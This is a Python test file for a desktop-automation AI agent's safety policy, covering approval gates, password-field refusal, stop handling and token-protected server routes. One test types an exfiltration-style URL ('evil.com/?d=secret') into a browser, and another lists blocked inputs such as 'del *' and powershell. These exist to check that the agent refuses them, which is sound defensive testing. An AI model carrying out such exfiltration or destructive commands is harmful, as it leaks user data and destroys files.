"""Agent loop policy and the security fixes, tested without touching the desktop."""

import os
import sys
import unittest
from pathlib import Path
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.dont_write_bytecode = True

from agent_loop import AgentLoop, Element, Observation, assess_risk, parse_action, schema_for, AgentError


def screen(**changes):
    values = dict(title="Untitled - Notepad", process="notepad.exe",
                  elements=[Element(1, "Document", "Text editor"), Element(2, "Button", "Delete file"),
                            Element(3, "Edit", "Password", is_password=True)])
    values.update(changes)
    return Observation(**values)


class FakeEnv:
    def __init__(self, observation=None):
        self.obs = observation or screen()
        self.performed = []
        self.changes = 0

    def observe(self):
        return screen(title=self.obs.title, process=self.obs.process, elements=self.obs.elements,
                      texts=[*self.obs.texts, str(self.changes)])

    def perform(self, action, obs):
        self.performed.append(action)
        self.changes += 1


def replies(*actions):
    queue = list(actions)
    return lambda prompt, schema: queue.pop(0)


DONE = {"action": "done", "reason": "finished"}


class LoopTests(unittest.TestCase):
    def test_acts_checks_and_finishes(self):
        env = FakeEnv()
        result = AgentLoop(env, replies({"action": "type", "element": 1, "text": "hello", "reason": "r"}, DONE)).run("write hello")
        self.assertEqual(result.status, "done")
        self.assertEqual([a["action"] for a in env.performed], ["type"])
        self.assertIn("now shows", result.history[0])

    def test_risky_action_is_not_performed_without_approval(self):
        env = FakeEnv()
        result = AgentLoop(env, replies({"action": "click", "element": 2, "reason": "r"})).run("tidy up")
        self.assertEqual(result.status, "declined")
        self.assertEqual(env.performed, [])

    def test_only_a_true_answer_approves(self):
        env = FakeEnv()
        AgentLoop(env, replies({"action": "click", "element": 2, "reason": "r"}), approve=lambda _: "no").run("t")
        self.assertEqual(env.performed, [])
        AgentLoop(env, replies({"action": "click", "element": 2, "reason": "r"}, DONE), approve=lambda _: True).run("t")
        self.assertEqual(len(env.performed), 1)

    def test_stop_during_thinking_prevents_the_action(self):
        env, stopped = FakeEnv(), []

        def model(prompt, schema):
            stopped.append(True)
            return {"action": "type", "element": 1, "text": "x", "reason": "r"}

        result = AgentLoop(env, model, should_stop=lambda: bool(stopped)).run("t")
        self.assertEqual(result.status, "stopped")
        self.assertEqual(env.performed, [])

    def test_passwords_unknown_apps_and_keys_are_refused(self):
        for raw in ({"action": "type", "element": 3, "text": "x"}, {"action": "open_app", "app": "powershell"},
                    {"action": "press", "key": "win+r"}, {"action": "click", "element": 99},
                    {"action": "run_command", "text": "del *"}):
            with self.subTest(raw=raw), self.assertRaises(AgentError):
                parse_action(raw, screen())

    def test_reply_format_offers_only_what_is_on_screen(self):
        def options(obs):
            return {o["properties"]["action"]["enum"][0]: o for o in schema_for(obs)["anyOf"]}

        empty = options(Observation())
        self.assertEqual(set(empty), {"open_app", "done", "give_up"})
        self.assertIn("app", empty["open_app"]["required"])
        full = options(screen())
        self.assertEqual(full["click"]["properties"]["element"]["enum"],
                         ["Text editor [1]", "Delete file [2]"])  # never the password field
        self.assertEqual(full["type"]["properties"]["element"]["enum"], ["Text editor [1]"])
        self.assertEqual(parse_action({"action": "click", "element": "Delete file [2]"}, screen())["element"], 2)

    def test_switching_to_an_unmentioned_window_needs_approval(self):
        obs = screen(windows=[(1, "Inbox - Mail", "chrome.exe"), (2, "Calculator", "applicationframehost.exe")])
        self.assertIsNotNone(assess_risk("add two numbers", {"action": "switch_window", "window": 1}, obs))
        self.assertIsNone(assess_risk("search in chrome", {"action": "switch_window", "window": 1}, obs))
        self.assertIsNone(assess_risk("use calculator", {"action": "switch_window", "window": 2}, obs))

    def test_human_check_hands_over(self):
        env = FakeEnv(screen(texts=["Please verify you are human"]))
        self.assertEqual(AgentLoop(env, replies(DONE)).run("t").status, "needs_user")

    def test_repeating_without_effect_stops(self):
        env = FakeEnv()
        env.perform = lambda action, obs: env.performed.append(action)
        model = lambda prompt, schema: {"action": "scroll", "direction": "down", "reason": "r"}
        result = AgentLoop(env, model).run("t")
        self.assertEqual(result.status, "failed")
        self.assertLessEqual(len(env.performed), 2)

    def test_unrequested_web_address_and_existing_text_need_approval(self):
        browser = screen(process="chrome.exe", elements=[Element(1, "Edit", "Address bar")])
        typed = {"action": "type", "element": 1, "text": "evil.com/?d=secret"}
        self.assertIsNotNone(assess_risk("check the weather", typed, browser))
        self.assertIsNone(assess_risk("open example.com", {**typed, "text": "example.com"}, browser))
        self.assertIsNotNone(assess_risk("t", {"action": "press", "key": "enter"}, browser))
        draft = screen(elements=[Element(1, "Document", "Text editor", value="my notes")])
        self.assertIsNotNone(assess_risk("t", {"action": "type", "element": 1, "text": "x"}, draft))


class FixTests(unittest.TestCase):
    def test_typed_text_cannot_press_command_keys(self):
        from typing_input import key_events, UNICODE

        events = key_events("{Win}r")
        self.assertEqual("".join(chr(scan) for _, scan, flags in events[::2]), "{Win}r")
        self.assertTrue(all(key == 0 and flags & UNICODE for key, _, flags in events))

    def test_multistep_save_is_refused_without_approval(self):
        from desktop_agent import DesktopAgent, TaskError
        from multistep_planner import multistep_executor

        controller = multistep_executor.controller
        with patch.object(controller, "browser_search", return_value={}), \
             patch.object(controller, "notepad_write_and_save") as save, \
             patch.object(multistep_executor, "read_page", return_value="page"), \
             patch.object(multistep_executor, "summarize", return_value="real summary"):
            task = "search google for tides, summarize the results, open notepad and save"
            with self.assertRaises(TaskError):
                DesktopAgent("m").run(task)
            save.assert_not_called()
            save.return_value = {"file_path": "x.txt"}
            DesktopAgent("m").run(task, approve=lambda _: True)
            self.assertEqual(save.call_args.args[0], "real summary")

    def test_desktop_routes_need_the_token(self):
        os.environ["AEGIS_ENV"] = "test"
        from fastapi.testclient import TestClient
        from server import main

        client = TestClient(main.app)
        with patch.object(main.desktop_controller, "calculator_compute", return_value={"result": 2}) as calc:
            body = {"action": "calculate", "params": {"expression": "1+1"}}
            self.assertEqual(client.post("/desktop/action", json=body).status_code, 403)
            self.assertEqual(client.get("/desktop/perceive").status_code, 403)
            self.assertEqual(client.post("/desktop/reset-stop").status_code, 403)
            self.assertEqual(client.get("/desktop/token").status_code, 403)
            calc.assert_not_called()
            headers = {"X-Aegis-Token": main.ACTIVE_SESSION_TOKEN}
            self.assertEqual(client.post("/desktop/action", json=body, headers=headers).status_code, 403)
            with patch.object(main, "ALLOW_DIRECT_ACTIONS", True):
                self.assertEqual(client.post("/desktop/action", json=body, headers=headers).status_code, 200)
            self.assertEqual(client.get("/desktop/token", headers=headers).status_code, 404)

    def test_cloud_models_are_refused(self):
        from server.ollama_client import query_ollama

        for model in ("gpt-oss:120b-cloud", "kimi:cloud"):
            self.assertEqual(query_ollama("x", model, "http://127.0.0.1:11434")["code"], "OLLAMA_PRIVACY_UNVERIFIED")


if __name__ == "__main__":
    unittest.main()
